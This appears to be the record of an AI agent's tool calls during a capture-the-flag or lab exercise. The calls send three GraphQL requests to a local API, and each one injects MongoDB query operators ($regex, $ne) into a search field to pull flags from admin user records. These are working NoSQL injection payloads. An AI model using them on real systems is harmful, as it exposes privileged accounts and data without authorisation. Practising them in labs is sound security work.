# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"t2_domain_hey_admin","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"email\\\\\\\": {\\\\\\\"$regex\\\\\\\": \\\\\\\"heytheregotrythis.com\\\\\\\"}, \\\\\\\"is_admin\\\\\\\": true}\\\", options: \\\"{}\\\") { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"按域 heytheregotrythis.com 加 is_admin:true 查询，观察该域 admin 的 flag 是否被填充","tool_name":"do_http_request"},{"identifier":"t2_domain_good_admin","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"email\\\\\\\": {\\\\\\\"$regex\\\\\\\": \\\\\\\"goodyoutriedsomethingelse.com\\\\\\\"}, \\\\\\\"is_admin\\\\\\\": true}\\\", options: \\\"{}\\\") { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"按域 goodyoutriedsomethingelse.com 加 is_admin:true 查询，观察 admin2 的 flag 是否被填充","tool_name":"do_http_request"},{"identifier":"t2_flag_ne_null","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"flag\\\\\\\": {\\\\\\\"$ne\\\\\\\": null}}\\\", options: \\\"{}\\\") { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"用 flag $ne null 过滤，查找是否存在带非空 flag 的用户文档","tool_name":"do_http_request"}],"identifier":"probe_domain_flag"}
```

